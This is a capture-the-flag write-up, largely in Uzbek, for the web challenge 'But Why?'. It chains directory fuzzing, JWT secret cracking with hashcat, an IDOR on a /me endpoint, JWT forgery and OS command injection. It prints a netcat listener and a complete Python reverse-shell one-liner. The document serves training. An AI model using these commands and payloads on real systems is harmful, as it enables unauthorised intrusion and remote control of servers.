# But Why?

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2BA7819A3D8F6ACC`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/but-why/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/but-why/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

(Challenge description unavailable — provided to players via CTFd.) A web application with multiple chained vulnerabilities.

## Concept

(Challenge description unavailable — provided to players via CTFd.) A web application with multiple chained vulnerabilities.

## Objective

Reproduce the documented solution for But Why? and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Reconnaissance — Directory Fuzzing
- 3. JWT Token Brute-Force
- 5. IDOR — `/me` Endpoint orqali Boshqa Foydalanuvchilarning Ma'lumotlari
- 8. OS Command Injection → Reverse Shell

## Tools

gobuster, dirb, netcat, python, hashcat

## Phases

### recon: 1. Reconnaissance — Directory Fuzzing

Birinchi qadam sifatida saytda yashirin fayllarni topish uchun gobuster dan foydalanamiz: Natija: note.txt fayli topildi. Faylni analiz qilish natijasida quyidagi ma'lumotlar aniqlandi: Username: turandev Password: <REDACTED_SECRET> Ushbu credentials yordamida veb saytga muvaffaqiyatli autentifikatsiyadan o'tdik.

```bash
gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -x txt
```

### exploitation: 3. JWT Token Brute-Force

Brauzerning localStorage-dan JWT token olindi. Tokenni hashcat yordamida brute-force qilamiz: Natija: JWT ning secret key muvaffaqiyatli topildi.

```bash
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

### analysis: 5. IDOR — `/me` Endpoint orqali Boshqa Foydalanuvchilarning Ma'lumotlari

Fuzzing jarayonida /me endpointi topildi. Ushbu endpoint'ga user_id parametrini MD5 hash ko'rinishida yuborishda IDOR zaiflikni aniqladik — ya'ni boshqa foydalanuvchilarning ma'lumotlarini ham olish mumkin: Javoblar o'rganilganda roli manager bo'lgan NavkarX foydalanuvchisi aniqlandi.

Documented artifact:
GET /me?user_id=

### exploitation: 8. OS Command Injection → Reverse Shell

Xabar yuborish maydonida OS Command Injection zaiflikni aniqladik. Netcat orqali listener ochib, reverse shell olamiz: Listener (attacker machine): Payload (input maydoniga): Natija: Muvaffaqiyatli reverse shell olindi! 🎉

```bash
nc -lvnp 5555
```

### exploitation: 8. OS Command Injection → Reverse Shell (command 2)

Xabar yuborish maydonida OS Command Injection zaiflikni aniqladik. Netcat orqali listener ochib, reverse shell olamiz: Listener (attacker machine): Payload (input maydoniga): Natija: Muvaffaqiyatli reverse shell olindi! 🎉

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",5555));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'
```

### exploitation: Attack Chain Xulosa

Writeup by: Turan Security | CTF: But Why?*

Documented artifact:
Directory Fuzzing (gobuster)
        ↓
Credentials topish (note.txt)
        ↓
Web saytga login
        ↓
JWT Token olish (localStorage)
        ↓
JWT Brute-Force (hashcat)  →  Secret Key topildi
        ↓
IDOR (/me endpoint)  →  Manager foydalanuvchisi aniqlandi
        ↓
JWT Forgery  →  Manager sifatida login
        ↓
OS Command Injection  →  Reverse Shell 🐚

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/but-why/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/but-why/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
